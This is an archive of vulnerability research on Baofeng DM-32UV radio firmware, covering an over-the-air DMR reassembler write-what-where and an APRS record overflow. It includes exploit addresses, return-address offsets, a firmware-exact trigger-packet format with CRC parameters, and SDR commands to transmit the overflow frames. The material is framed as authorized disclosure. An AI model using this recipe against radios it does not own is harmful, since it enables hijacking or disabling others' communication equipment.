# Research archive

The maintained stock-radio instructions are in [README.md](README.md). This archive preserves the source analysis, including superseded claims and laboratory instrumentation. Its paths and commands are historical records. The current [APRS receive-to-LED proof](README.md#aprs-a-comma-a-stack-and-two-leds) supersedes the archived uncertainty about RF reachability and identifies the popup overflow separately from the record-store overflow.

# Historical reference archive

This file consolidates the earlier Markdown without discarding the research record. Source paths identify the former files; dated claims, failed trials, and superseded advice remain historical. Use the root README for current conclusions and replay commands.

## Source index

- [`README.md`](#doc-readme-md)
- [`APRSOverflow/README.md`](#doc-aprsoverflow-readme-md)
- [`APRSOverflow/iq/README.md`](#doc-aprsoverflow-iq-readme-md)
- [`APRSOverflow/memory_notes/dm32-aprs-packet-format.md`](#doc-aprsoverflow-memory-notes-dm32-aprs-packet-format-md)
- [`APRSOverflow/memory_notes/dm32-stock-aprs-overflow.md`](#doc-aprsoverflow-memory-notes-dm32-stock-aprs-overflow-md)
- [`APRSOverflow/memory_notes/harvard-overflow-impact.md`](#doc-aprsoverflow-memory-notes-harvard-overflow-impact-md)
- [`APRSOverflow/tools/README.md`](#doc-aprsoverflow-tools-readme-md)
- [`APRSOverflow/writeups/DM32_APRS_RECEPTION_MAP.md`](#doc-aprsoverflow-writeups-dm32-aprs-reception-map-md)
- [`APRSOverflow/writeups/STOCK_APRS_STACK_OVERFLOW.md`](#doc-aprsoverflow-writeups-stock-aprs-stack-overflow-md)
- [`APRSOverflow/writeups/STOCK_EXPLOIT_GEOMETRY.md`](#doc-aprsoverflow-writeups-stock-exploit-geometry-md)
- [`APRSOverflow/writeups/STOCK_LC_ACCUMULATION_OOB.md`](#doc-aprsoverflow-writeups-stock-lc-accumulation-oob-md)
- [`Firmware/README.md`](#doc-firmware-readme-md)
- [`Firmware/audited_firmware/AUDIT_SCOPE.md`](#doc-firmware-audited-firmware-audit-scope-md)
- [`Firmware/known_vulnerable/IMPACT_MATRIX.md`](#doc-firmware-known-vulnerable-impact-matrix-md)
- [`Firmware/known_vulnerable/VULNERABLE_VERSIONS.md`](#doc-firmware-known-vulnerable-vulnerable-versions-md)
- [`Firmware/known_vulnerable/dm32-family-firmware-impact.md`](#doc-firmware-known-vulnerable-dm32-family-firmware-impact-md)
- [`Firmware/memory_notes/dm32-clean-stock-landing.md`](#doc-firmware-memory-notes-dm32-clean-stock-landing-md)
- [`Firmware/memory_notes/dm32-exploit-primitives-ucos.md`](#doc-firmware-memory-notes-dm32-exploit-primitives-ucos-md)
- [`Firmware/memory_notes/dm32-exploit-primitives.md`](#doc-firmware-memory-notes-dm32-exploit-primitives-md)
- [`Firmware/memory_notes/dm32-fd6818-rf-rx.md`](#doc-firmware-memory-notes-dm32-fd6818-rf-rx-md)
- [`Firmware/memory_notes/dm32-gadget-scan.md`](#doc-firmware-memory-notes-dm32-gadget-scan-md)
- [`Firmware/memory_notes/dm32-hw-lcd-atwill-reflash.md`](#doc-firmware-memory-notes-dm32-hw-lcd-atwill-reflash-md)
- [`Firmware/memory_notes/dm32-reassembler-crypto-independence.md`](#doc-firmware-memory-notes-dm32-reassembler-crypto-independence-md)
- [`Firmware/memory_notes/dm32uv-cps-serial-protocol.md`](#doc-firmware-memory-notes-dm32uv-cps-serial-protocol-md)
- [`Firmware/memory_notes/radiofoundry-dm32-hardware-spec.md`](#doc-firmware-memory-notes-radiofoundry-dm32-hardware-spec-md)
- [`Firmware/memory_notes/ucos3-ck803-playground.md`](#doc-firmware-memory-notes-ucos3-ck803-playground-md)
- [`Firmware/modded_stock_debuglink/STOCK_DEBUGLINK_PATCH.md`](#doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md)
- [`Firmware/modded_stock_debuglink/dbg2/README.md`](#doc-firmware-modded-stock-debuglink-dbg2-readme-md)
- [`Firmware/modded_stock_debuglink/dm32-stock-debuglink-patch.md`](#doc-firmware-modded-stock-debuglink-dm32-stock-debuglink-patch-md)
- [`Firmware/ram_backtrace_patch/RAM_BACKTRACE_NOTES.md`](#doc-firmware-ram-backtrace-patch-ram-backtrace-notes-md)
- [`Firmware/ram_backtrace_patch/dm32-fault-handler-regdump.md`](#doc-firmware-ram-backtrace-patch-dm32-fault-handler-regdump-md)
- [`Firmware/writeups/DM32UV_CPS_PROTOCOL.md`](#doc-firmware-writeups-dm32uv-cps-protocol-md)
- [`Firmware/writeups/DM32_032_GADGET_SCAN.md`](#doc-firmware-writeups-dm32-032-gadget-scan-md)
- [`Firmware/writeups/DM32_032_LIVE_TARGET_MAP.md`](#doc-firmware-writeups-dm32-032-live-target-map-md)
- [`Firmware/writeups/EXPLOIT_PRIMITIVES.md`](#doc-firmware-writeups-exploit-primitives-md)
- [`Firmware/writeups/EXPLOIT_PRIMITIVES_UCOS.md`](#doc-firmware-writeups-exploit-primitives-ucos-md)
- [`Firmware/writeups/FLASHING_VS_LIVE_INJECTION.md`](#doc-firmware-writeups-flashing-vs-live-injection-md)
- [`Firmware/writeups/control_flow_redirection_target_catalog.md`](#doc-firmware-writeups-control-flow-redirection-target-catalog-md)
- [`Firmware/writeups/memory_corruption_primitives.md`](#doc-firmware-writeups-memory-corruption-primitives-md)
- [`Firmware/writeups/poc/README.md`](#doc-firmware-writeups-poc-readme-md)
- [`Firmware/writeups/rtos_flow_redirection_targets.md`](#doc-firmware-writeups-rtos-flow-redirection-targets-md)
- [`FrameReassembler/README.md`](#doc-framereassembler-readme-md)
- [`FrameReassembler/iq/README.md`](#doc-framereassembler-iq-readme-md)
- [`FrameReassembler/memory_notes/dm32-live-injection-findings.md`](#doc-framereassembler-memory-notes-dm32-live-injection-findings-md)
- [`FrameReassembler/memory_notes/dm32-screen-poc-qemu.md`](#doc-framereassembler-memory-notes-dm32-screen-poc-qemu-md)
- [`FrameReassembler/memory_notes/dm32-stock-lc-oob.md`](#doc-framereassembler-memory-notes-dm32-stock-lc-oob-md)
- [`FrameReassembler/tools/README.md`](#doc-framereassembler-tools-readme-md)
- [`FrameReassembler/writeups/DM32_BUG2_RF_WRITE_RECIPE.md`](#doc-framereassembler-writeups-dm32-bug2-rf-write-recipe-md)
- [`FrameReassembler/writeups/IQ_DECODE.md`](#doc-framereassembler-writeups-iq-decode-md)
- [`FrameReassembler/writeups/ONEPAGER_DMR_REASSEMBLER_WWW.md`](#doc-framereassembler-writeups-onepager-dmr-reassembler-www-md)
- [`FrameReassembler/writeups/STOCK_BUG2_WEAPONIZATION.md`](#doc-framereassembler-writeups-stock-bug2-weaponization-md)
- [`FrameReassembler/writeups/bug2-ota-ucos-RESULT.md`](#doc-framereassembler-writeups-bug2-ota-ucos-result-md)
- [`FrameReassembler/writeups/bug2-stock-ota-RESULT.md`](#doc-framereassembler-writeups-bug2-stock-ota-result-md)
- [`LEDblinkPayload/README.md`](#doc-ledblinkpayload-readme-md)
- [`LEDblinkPayload/RUNBOOK_RF_LED_RCE_v2.md`](#doc-ledblinkpayload-runbook-rf-led-rce-v2-md)
- [`LEDblinkPayload/notes/dm32-live-injection-findings.md`](#doc-ledblinkpayload-notes-dm32-live-injection-findings-md)
- [`QEMU_1to1/FIDELITY_AUDIT.md`](#doc-qemu-1to1-fidelity-audit-md)
- [`QEMU_1to1/FLASHING.md`](#doc-qemu-1to1-flashing-md)
- [`QEMU_1to1/PORT_NOTES.md`](#doc-qemu-1to1-port-notes-md)
- [`QEMU_1to1/PORT_TO_HARDWARE.md`](#doc-qemu-1to1-port-to-hardware-md)
- [`QEMU_1to1/README.md`](#doc-qemu-1to1-readme-md)
- [`QEMU_1to1/qemu_patches/README.md`](#doc-qemu-1to1-qemu-patches-readme-md)
- [`QEMU_1to1/src/dmr/README.md`](#doc-qemu-1to1-src-dmr-readme-md)
- [`RFProofs/RELEASE_NOTES.md`](#doc-rfproofs-release-notes-md)
- [`RFProofs/cps/README.md`](#doc-rfproofs-cps-readme-md)
- [`RFProofs/fixtures/README.md`](#doc-rfproofs-fixtures-readme-md)
- [`RFProofs/tools/HARDWARE_RESULT.md`](#doc-rfproofs-tools-hardware-result-md)
- [`RFProofs/tools/HOTMIKE_RESULT.md`](#doc-rfproofs-tools-hotmike-result-md)
- [`RFProofs/tools/PORTABLE_PAYLOAD.md`](#doc-rfproofs-tools-portable-payload-md)
- [`RFProofs/tools/README.md`](#doc-rfproofs-tools-readme-md)
- [`RFProofs/tools/SCREEN_RESULT.md`](#doc-rfproofs-tools-screen-result-md)
- [`RFProofs/tools/STOCK_RESULT.md`](#doc-rfproofs-tools-stock-result-md)
- [`RFProofs/tools/TX_RESULT.md`](#doc-rfproofs-tools-tx-result-md)

---

<a id="doc-readme-md"></a>
## README.md

<a id="doc-readme-md--baofeng-dm-32uv--memory-corruption-research"></a>
### Baofeng DM-32UV — Memory Corruption Research

Reverse-engineering and exploitation research on the **Baofeng DM-32UV (DP570UV)** DMR handheld,
firmware **v1.01.032** (stock). The headline result is an **over-the-air write-what-where in the DMR
data-block reassembler** that was driven to **arbitrary RAM write → code execution on real silicon**
(operator-visible LED-on RCE), delivered entirely inside a received DMR data packet.

The completed [four-PoC suite](RFProofs/README.md) adds a stock CPS `RCEFLAG`, a visible LCD `PWNED`,
a bounded RX-to-TX pivot, and sustained microphone TX with an independent HackRF recording and
44.88 seconds of decoded DMR/AMBE audio. Exact replay plans, scripts, screenshots, and evidence are included.

Target platform: C-SKY **CK803S**, HR-C7000 baseband, Micrium **µC/OS-III**, FD6818 RF, XIP @
`0x03000000`. No MMU / no stack canary / no NX / no ASLR.

> **Authorization & disclosure.** This is authorized security research conducted on the author's **own**
> radios. All RF was **conducted / attenuated** (SDR → 80 dB pad → radio), never radiated. Published for
> coordinated disclosure and defensive awareness. Do not transmit on amateur/commercial DMR frequencies
> without a licence, and do not use this against radios you do not own.

---

<a id="doc-readme-md--layout"></a>
#### Layout

- **`RFProofs/`** — the four completed physical demonstrations, fresh-boot replay instructions, standalone CPS client, payload generators, QEMU comparisons, HackRF capture, DSD-FME decode, screenshots, and evidence. Start at [`RFProofs/README.md`](RFProofs/README.md).

- **`Firmware/`** — the shared platform foundation: memory map, hardware spec, µC/OS-III / CK803S facts,
  the exploit-primitive taxonomy (gadgets/callbacks), the CPS serial protocol, and the on-radio oracles
  (the **debuglink** peek/poke/ping patch and the RAM fault-handler register dump). Start at
  [`Firmware/README.md`](#doc-firmware-readme-md).
- **`FrameReassembler/`** — **bug #2**, the DMR reassembler write-what-where: the validated OTA write
  recipe, the weaponization writeup, the one-pager, the OTA result logs, and the full tool/payload set
  (`tools/`). Start at [`FrameReassembler/README.md`](#doc-framereassembler-readme-md).
- **`APRSOverflow/`** — **bug #1**, the APRS/text-record store overflow (`addAprsRecord`, `memcpy` into an
  80-byte record clamped only ≤600 → saved return address at record+116): the geometry, the reception map,
  the honest status (code defect validated; the earlier "OTA DoS" claim is **retracted** as a compose-only
  self-DoS, with an untested text/SMS-path lead noted). Start at [`APRSOverflow/README.md`](#doc-aprsoverflow-readme-md).
- **`LEDblinkPayload/`** — the human-visible **code-execution proof**: a tiny CK803S tick-hook stub placed
  in RAM (via bug #2) that blinks the front-panel LED every scheduler tick. Assembly, the three driver
  scripts (serial / OTA-instrumented / fully-OTA-blind), and agent-facing docs (`CLAUDE.md`/`AGENT.md`/
  `SKILL.md`). Start at [`LEDblinkPayload/README.md`](#doc-ledblinkpayload-readme-md).
- **`QEMU_1to1/`** — the **µC/OS-III CK803S emulation testbed**: an RTOS-accurate proxy for the stock radio
  under `qemu-system-cskyv2 -M dm32`, built so the exploit-critical geometry (context-switch frame, OS_TCB
  `StkPtr`, HR-C7000/FD6818 register sets, the pinned structs) matches the silicon **1:1** — the harness
  that lets a primitive proven in QEMU fire unchanged on hardware. See
  [`QEMU_1to1/README.md`](#doc-qemu-1to1-readme-md) and the [`QEMU_1to1/FIDELITY_AUDIT.md`](#doc-qemu-1to1-fidelity-audit-md)
  (honest: faithful at the RAM/exploit level, with the known gaps — e.g. the open-source `NamePtr` offset
  and the skipped PLL reclock — called out).

The two bugs in context: **bug #2 (reassembler WWW)** is the validated, RF-reachable primitive proven to
RCE (`FrameReassembler/`). **Bug #1 (the APRS-record overflow, `APRSOverflow/`)** is a validated code
defect whose earlier "OTA DoS" claim is **retracted** — treat it as compose-only / self-DoS, NOT
RF-reachable, and use bug #2 for all RF code-exec claims.

<a id="doc-readme-md--what-is-deliberately-not-in-this-repo"></a>
#### What is deliberately **not** in this repo

To keep this a clean, legal, self-supporting disclosure:

- **Vendor firmware images & disassembly** — the stock_032 flash dump / full progmem / disassembly and the
  official v1.01.048 image are **not redistributed** (Baofeng copyright; the flash dump also contains the
  bench radio's per-unit calibration/identity sector). Provenance and how to dump them is in
  [`Firmware/audited_firmware/AUDIT_SCOPE.md`](#doc-firmware-audited-firmware-audit-scope-md). The one firmware
  binary kept is the author's **own** debuglink build,
  `Firmware/modded_stock_debuglink/dbg2/out/DM32_032_dbg2_c5e2572a_full.bin`.
- **Large RF captures** — the multi-hundred-MB `.sc16` / `.cu8` IQ files are omitted (over GitHub's file
  limit and **regenerable** from `FrameReassembler/tools/`). See
  [`FrameReassembler/iq/README.md`](#doc-framereassembler-iq-readme-md).
- **Vendored Micrium sources** — the Apache-2.0 µC/OS-III / uC-CPU / uC-LIB that `QEMU_1to1/` builds against
  are not committed; fetch them (pinned commits) with [`QEMU_1to1/vendor/fetch.sh`](QEMU_1to1/vendor/fetch.sh).

<a id="doc-readme-md--quick-start-the-bug-2-ota-write-what-where"></a>
#### Quick start (the bug #2 OTA write-what-where)

For a complete, externally observable result, start with [`RFProofs/README.md`](RFProofs/README.md). The replacement tarball includes the four exact replay waveforms; Git checkouts can regenerate and hash-check them with `python3 RFProofs/tools/replay.py build all`.

1. Platform & addresses: `FrameReassembler/writeups/ONEPAGER_DMR_REASSEMBLER_WWW.md`.
2. The proven RF recipe + V math: `FrameReassembler/writeups/DM32_BUG2_RF_WRITE_RECIPE.md`.
3. Fire it: `FrameReassembler/tools/both/tx_crash.py` (run with `PYTHONPATH=FrameReassembler/tools/lib`).
4. Confirm on-radio over the debuglink: `Firmware/modded_stock_debuglink/dbg2/host/dbg2.py`
   (`peek` / `watch`), and the live findings in
   `FrameReassembler/memory_notes/dm32-live-injection-findings.md`.

Tool scripts that referenced the author's local research tree have had those absolute paths replaced with
`/path/to/dm32_mi_research` and `/tmp/scratch` placeholders — adjust them to your own layout.


---

<a id="doc-aprsoverflow-readme-md"></a>
## APRSOverflow/README.md

<a id="doc-aprsoverflow-readme-md--aprs-overflow-bug-1--dm-32uv-stock-032"></a>
### APRS Overflow (bug #1) — DM-32UV stock .032

Received-APRS store buffer overflow in `addAprsRecord`. **The code defect is validated;
the OTA "DoS confirmed" claims are RETRACTED; a new display-buffer lead is open.** Read this
file first — it is the honest status. Full chronology (including every retraction) is in
`memory_notes/dm32-stock-aprs-overflow.md`.

Target: Baofeng DM-32UV (DP570UV), C-SKY CK803S, XIP @ 0x03000000, firmware v1.01.032.
Authorized research on the owner's own radios; all RF conducted/attenuated.

---

<a id="doc-aprsoverflow-readme-md---validated--the-code-defect-static-re--qemucksim"></a>
#### ✅ VALIDATED — the code defect (static RE + QEMU/cksim)

`addAprsRecord @ 0x03061fdc` does `memcpy(dst = record[80 B in a 100 B frame], src = reassembly,
len)` at **memcpy `0x030620bc`**, with `len` clamped **only to ≤600**, never to the 80-byte record.
Frame pushes `r4-r11, r15`; `dst+116` overwrites the saved return address.
- No MMU / no stack canary / no NX on this µC/OS-III target.
- Full register + PC control from a 120-byte message was reproduced in the CK803S interpreter
  (`parser_audit/harness/cksim.py`) and real T-Head QEMU. See `writeups/STOCK_EXPLOIT_GEOMETRY.md`,
  `writeups/STOCK_APRS_STACK_OVERFLOW.md`.
- Impact characterization (Harvard arch impedes shellcode; control-flow hijack / DoS plausible):
  `memory_notes/harvard-overflow-impact.md`.

<a id="doc-aprsoverflow-readme-md---validated--the-aprs-dmr-wireframe-format"></a>
#### ✅ VALIDATED — the APRS DMR wire/frame format

`tools/dm32_aprs.py` is the firmware-faithful builder + validator, mirroring the receiver gate
for gate. All CRCs were de-blinded directly from the firmware (not ETSI-guessed):
- **CRC-9** @0x300c154: MSB-first, poly 0x059, init 0; per rate-1/2 confirmed block.
- **CRC-32** @0x300c224: MSB-first, poly 0x04C11DB7 (NON-reflected, MPEG-2 style), init 0, no final-xor; tail read little-endian.
- **Header CRC-16** @0x1021, mask 0x3333.
- **Classifier store gates** (0x3024e64→0x3024fd6): store iff DPF∈{2,3} AND SAP==3 (H[1]>>4) AND P[0]==0 AND P[5]==0x27 AND P[6]==0x7e AND CRC-32 ok. RX also gated by color code + timeslot.
Full field layout: `memory_notes/dm32-aprs-packet-format.md`. Reception map: `writeups/DM32_APRS_RECEPTION_MAP.md`.

<a id="doc-aprsoverflow-readme-md---retracted--ota-dos-confirmed"></a>
#### ❌ RETRACTED — "OTA DoS confirmed"

The 2026-11-26 "95 B hard lockup" and the earlier "40 B safe / 95 B crash" differentials were
**PSEARCH measurement artifacts** (polling PSEARCH puts the radio in PC-Program mode; exiting it
shows the boot logo, misread as a crash). `tools/confirm_95.py` builds that "original" 95 B frame as
`aprs_content(nmea + b'A'*…)` — a valid GPRMC with 'A' padding appended through the classifier path.

**On-radio re-measurement 2026-12-02** (RAM fault-handler oracle for CPU exceptions + a display-task
liveness oracle built from free-running RAM counters) swept that exact shape and found it
**CLEAN at every length 76→600 B** — no fault, no hang — with dedup and full-list confounds removed.
So the store-path saved-r15 smash does **not** reproduce on real silicon via the APRS-classifier path.

<a id="doc-aprsoverflow-readme-md---open-lead--the-textsms-display-path-not-yet-tested"></a>
#### 🧭 OPEN LEAD — the TEXT/SMS display path (not yet tested)

The DMR-data display dispatcher `0x305e270` routes by message-type bitmask: bit0→short-data
`0x305d598`, **bit1→text `0x305e10c`**, bit2/3→status. The text handler copies a ≤600-clamped
length into buffer **`0x3f83c`**, but the nearest live display globals sit only **~304 B above**
(`0x3f96c`, `0x3fa48`, `0x3fa55`, `0x3fa94`, in the display-RAM region by the redraw counters).
So a received **text message > ~304 decoded bytes could overflow into display RAM** and hang the
display task while the idle loop stays alive — matching the owner's "popup there, screen locked,
not hard-locked" report. The copy precedes the `0x389fc` bit6 display-enable gate. **No tool builds
a DMR text/SMS frame yet.** Details in `memory_notes/dm32-stock-aprs-overflow.md` (top banner).

---

<a id="doc-aprsoverflow-readme-md--files"></a>
#### Files
- `writeups/` — STOCK_APRS_STACK_OVERFLOW (core), STOCK_EXPLOIT_GEOMETRY, DM32_APRS_RECEPTION_MAP, STOCK_LC_ACCUMULATION_OOB.
- `memory_notes/` — the honest master record + validated frame format + impact note.
- `tools/` — sorted by SDR target (see `tools/README.md`): `tools/hackrf/confirm_95.py` (the original
  shot), `tools/lib/` (SDR-agnostic builders/framing: `dm32_aprs.py`, `dmr_coding.py`, `dmr_frame.py`,
  `aprs_payload.py`, `fire_corrected.py`).
- `iq/` — baseband captures sorted by SDR: `iq/hackrf/` (`.cu8`) and `iq/bladerf/` (`.sc16`); see
  `iq/README.md` for the groups (`dmr_aprs_*`, `threshold_ms_dmo/`, `campaign_sweep/`) and replay commands.


---

<a id="doc-aprsoverflow-iq-readme-md"></a>
## APRSOverflow/iq/README.md

<a id="doc-aprsoverflow-iq-readme-md--aprs-overflow--iq-captures-sorted-by-sdr"></a>
### APRS Overflow — IQ captures (sorted by SDR)

bug #1 (APRS-classifier) baseband, split by the SDR that plays it:
- **`hackrf/`** — `.cu8` (uint8 interleaved I/Q), play with `hackrf_transfer`.
- **`bladerf/`** — `.sc16` (SC16Q11 interleaved int16), play with `bladeRF-cli` (load the FPGA first — `bladerf-fpga` skill).

Same signal content, two formats. **Sample rate 2.0 MS/s. Channel:** DM-32 ch8, 145.525 MHz, CC1, TS1
(digital/DMR mode — a data frame is silently ignored on FM). Owner's own radio, conducted/attenuated only.

```
# HackRF  (.cu8)
hackrf_transfer -t hackrf/<file>.cu8 -f 145525000 -s 2000000 -a 1 -x 45
# bladeRF (.sc16)
bladeRF-cli -e "set frequency tx 145525000; set samplerate tx 2000000; set bandwidth tx 1500000; set gain tx -20; tx config file=bladerf/<file>.sc16 format=sc16q11; tx start; tx wait"
```

<a id="doc-aprsoverflow-iq-readme-md--contents-present-in-both-hackrf-and-bladerf-unless-noted"></a>
#### Contents (present in both `hackrf/` and `bladerf/` unless noted)
- `dmr_aprs_40 / 95 / 140` — APRS-classifier records (valid GPRMC + 'A' padding), 40/95/140 B. The **95 B**
  is the "original crash" frame — ⚠️ re-measured 2026-12-02 as **CLEAN** (no fault/hang) under the
  fault-handler + display-liveness oracle; kept as the exact validated frame, not a working crash.
- `dmr_valid_pos.cu8` — minimal valid position record (baseline control). *(hackrf only)*
- `poc_oversized_aprs_140.sc16` — staged oversized PoC (149 B ≫ 80 B slot). *(bladerf only, 63 MB)*
- `threshold_ms_dmo/` — 2026-11-26 bench threshold sweep (`dmr_ms_40..140` + `dmr_dmo_140`),
  `ax25_ui_frame(oversized_info())` payloads with MS/DMO direct-mode sync (present in both SDR dirs).
- `campaign_sweep/` — benign vs `ovf_130/160/200/240`, BS and MS sync. *(hackrf/.cu8 only)*

All regenerable from `../tools/lib/` builders.


---

<a id="doc-aprsoverflow-memory-notes-dm32-aprs-packet-format-md"></a>
## APRSOverflow/memory_notes/dm32-aprs-packet-format.md

---
name: dm32-aprs-packet-format
description: "Exact DMR wire format the DM-32 stores as an APRS Info record (the bug#1 trigger packet) + synthesis status"
metadata:
  node_type: memory
  type: reference
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-27T08:52:26.846Z
---

RE-resolved (two subagent traces of GD25Q80_xip v032) wire format a DMR short-data packet must have for the DM-32UV to store ONE "APRS Info" record (stop "List is empty"), which is also the [[dm32-stock-aprs-overflow]] trigger. Over-length = overflow (addAprsRecord 0x3061fdc, 80-byte slot, unchecked memcpy @0x30620bc).

**DMR data header (12B):** H[0] low-nibble DPF = **2 or 3** (both reach the APRS classifier via block handler 0x3024fd8); H[1]=**0x30** (SAP = H[1]>>4 must == **3**); H[2..4]=dest LLID (BE, **any accepted — no dest-ID gate**); H[5..7]=src LLID; H[8]=(F<<7)|BF (blocks-to-follow, completion gate); H[10..11]=header CRC (validator 0x30271e4; ETSI CRC-16-CCITT mask 0x3333).

**Reassembled payload P (maps to struct 0x3bfd4 at K=0x5A, so struct[0x5f]=P[5]):**
- P[0]=**0x00** (required), P[1..3]=0x00, P[4]=lat-hi byte (→struct[0x34]=(P4<<8)|0x27)
- P[5]=**0x27**, P[6]=**0x7e** (REQUIRED app tag; TX emits `27 7e 27 7e` so P[5..8]=27 7e 27 7e)
- P[9..]= ASCII `$GPRMC,<hhmmss.ss>,A,<ddmm.mmmm>,<N/S>,<dddmm.mmmm>,<E/W>,<spd>,<crs>,<ddmmyy>,,,A*HH\r\n` (XOR-checksum validated by 0x3011940 for the detail view)
- P[31],P[32] → struct[0x38] (2nd position word; any value, no gate)
- P[len-4:len] = **CRC-32 of P[0..len-5], LITTLE-endian** (REQUIRED; fn 0x300c224; bit1 of struct[0x394] set on mismatch → classifier returns 0x800 error, not stored)

**Classifier (0x3024e64→0x3024fd6) stores (returns 0x2000) iff:** DPF-class∈{2,3} AND SAP==3 AND P[0]==0 AND P[5]==0x27 AND P[6]==0x7e AND CRC-32 ok. RX gating otherwise = color-code + timeslot only (CC1 for ch8).

**Per-block gotcha:** block handler 0x3024fd8 strips the **first 2 bytes of every data block (DBSN+CRC-9, confirmed-style)** unconditionally and verifies CRC-9 (fn 0x300c154, rate masks 0xF0 / 0x1FF / 0x10F for rate 1/2 · 3/4 · full) — block not counted toward completion if CRC-9 bad. So build **confirmed (DPF3) blocks: [DBSN(7b)+CRC9(9b)][10 payload bytes]** per rate-1/2 block.

**ALL CRCs DE-BLINDED from firmware (2026-11-27, read GD25Q80_xip .dis directly — no ETSI guessing):**
- **CRC-9** primitive @0x300c154: MSB-first, poly **0x059** (x^9+x^6+x^4+x^3+1), 9-bit. Per rate-1/2 confirmed block (receiver @0x3024fd8): `raw=crc9(init=0, 80 DATA bits)` THEN `crc9(.,7 DBSN bits)` — **DATA first, then DBSN** — final `crc=(~raw ^ 0xF0)&0x1FF` (0xF0=rate-1/2 mask @0x370; 0x1FF/0x10F for rate 3/4·full). On-air block: `byte0=(DBSN<<1)|(crc>>8)`, `byte1=crc&0xFF`, then 10 data bytes. CRC-9 init proven 0 in-code.
- **CRC-32** primitive @0x300c224: MSB-first, poly **0x04C11DB7** (NON-reflected; NOT zlib 0xEDB88320), **init 0** (zeroed @0x3024e1e), no reflection, no final-xor; accumulated over all block DATA bytes except the trailing 4; compared directly to the 4 tail bytes read **little-endian**. (Cross-checked: my impl gives the CRC-32/MPEG-2 check 0x0376E6E7.)
- **Header CRC-16** @0x1021 mask 0x3333 confirmed (masks table @0x368=0xAAAA/0x36c=0xCCCC).
- **addAprsRecord @0x3061fdc**: 80-byte record (`movi r4,80`), list of 50 (shifting). memcpy @**0x30620bc** `memcpy(stackbuf[80], src, len)` with len = caller arg1, **UNCLAMPED**; stackbuf is r14+16 in a 100-byte frame after `push r4-r11,r15`, so src **offset ~116 overwrites saved r15 = return address**. len≤80 → clean store; len≥~120 → PC-control overflow. See [[harvard-overflow-impact]].

**Synthesis COMPLETE + validated (tooling `~/Documents/dm32_mi_research/hackrf/dmr_tx/`):** `dm32_aprs.py` (firmware-faithful builder + validator — mirrors the receiver gate-for-gate), `gen_campaign.py` (IQ/.cu8 frames), `run_campaign.py` (autonomous TX + digirig-audio crash oracle). A synthesized frame passes **all 10 firmware store gates** in sim, and **dsd-fme -fs decodes it**: "Confirmed Delivery, SAP 03, BLOCKS 07, Source/Target, Color Code 01", data blocks as **R12C (rate-1/2 Confirmed) with NO CRC-9 error**. **SYNC: MS/DM (Mobile-Station Direct Mode) is the correct sync for the simplex radio** (dsd-fme shows "MS/DM MODE/MONO" clean; BS throws CACH errors — BS was the likely prior PHY blocker). **dst LLID = radio's configured Upload ID** (CURRENTLY **4**; user will set **9057** via CPS once serial is up). See [[dm32-hardware-trigger-status]].


---

<a id="doc-aprsoverflow-memory-notes-dm32-stock-aprs-overflow-md"></a>
## APRSOverflow/memory_notes/dm32-stock-aprs-overflow.md

---
name: dm32-stock-aprs-overflow
description: Stock DM-32 firmware APRS-message stack buffer overflow (candidate RCE/DoS) found by static RE
metadata:
  node_type: memory
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-12-03T02:41:38.231Z
---

Stock DM-32 firmware (GD25080ETIG.BIN, C-SKY CK803S XIP@0x03000000) has a stack buffer overflow
in the APRS received-message store, found 2026-11-24 by static RE of the symbol-less objdump.

**🧭 2026-12-02 RECONCILIATION + NEW LEAD (text/SMS path 0x305e10c → display buffer 0x3f83c).** Owner pointed me back at these .md files for "the original crashing format" and said to try SMS text. Two findings:
(1) **The "original 95B hard-lock" frame (confirm_95.py) is `A.aprs_content(nmea + b'A'*...)` — a valid GPRMC with 'A' padding appended, through the APRS-CLASSIFIER store path.** That is the EXACT shape my rigorous 2026-12-02 fault-handler+liveness oracle has since swept 76..600 B **CLEAN**. So the original crash does NOT reproduce on the APRS-classifier path with a far better oracle than the 2026-11-26 PSEARCH method → the 95B "hard lock" was very likely another PSEARCH-class artifact (consistent with the many retractions below), UNLESS a config/subtype differs. The `dmr_ms_*/dmr_aprs_*/dmr_dmo_*.cu8` bundled frames are `ax25_ui_frame(oversized_info())` (AX.25-UI), a THIRD format, also not the text path.
(2) **The genuinely UNTESTED path = DMR TEXT/SMS.** Clean decode of the DMR-data display dispatcher **0x305e270**: reads a msg-type bitmask via `0x300cdc8(idx 9)` and routes bit0→short-data `0x305d598`, **bit1→TEXT `0x305e10c`**, bit2/bit3→status `0x305eda4`. Text handler **0x305e10c**: gets len via `0x302012c`→stores to **0x3ed78** (aprsMsg.len); `cmphs 599,len`→**clamps to 600 only** (the 0x305e142 clamp); copies `len` bytes via `0x302013c` into buffer **0x3f83c** + NUL-terminates at `0x3f83c[len]`; THEN gate: byte@**0x389fc bit6** (andi 64) — if clear, bails before inbox/display call `0x3061540`. **CRITICAL GEOMETRY: nearest referenced globals above 0x3f83c are 0x3f96c (+304 B), 0x3fa48, 0x3fa55, 0x3fa94 — all in the DISPLAY-RAM region next to the UI counters 0x3fc20/0x3fAAC. But the clamp allows up to 600 B.** So a received TEXT message with >~304 decoded bytes OVERFLOWS 0x3f83c into live display globals = data-corruption that hangs the DISPLAY TASK while the idle loop (debuglink) stays alive = EXACT match for owner's "APRS popup there, screen locked, not hard-locked, just unplugged from serial." **The overflow copy PRECEDES the 0x389fc-bit6 enable gate** (so corruption may occur even with message display off; only the inbox-add is gated). My APRS-classifier sweeps NEVER hit 0x305e10c — it needs a real DMR text/SMS (Defined-Short-Data, index-9 bit1), which NO tool builds yet (dmr_frame.py does DPF2/3 only). **NEXT:** build a Defined-Short-Data UTF-16 text frame (or have bench Radio B send a genuine text to Radio A — two-radio bench per [[dm32-bench-radios]]); PEEK 0x3ed78/0x3f83c over debuglink to CONFIRM routing to 0x305e10c; then sweep decoded-text length across the ~304 B boundary with the liveness oracle (UI counters 0x3fc20/0x3e904/0x3fdbc). Enable question (owner asked "does SMS need enabling?"): inbox/display is gated by 0x389fc bit6 (a settings byte, heavily ref'd in 0x3011xxx menu code) — confirm by sending ONE short text and seeing if it displays; the buffer copy itself looks ungated.

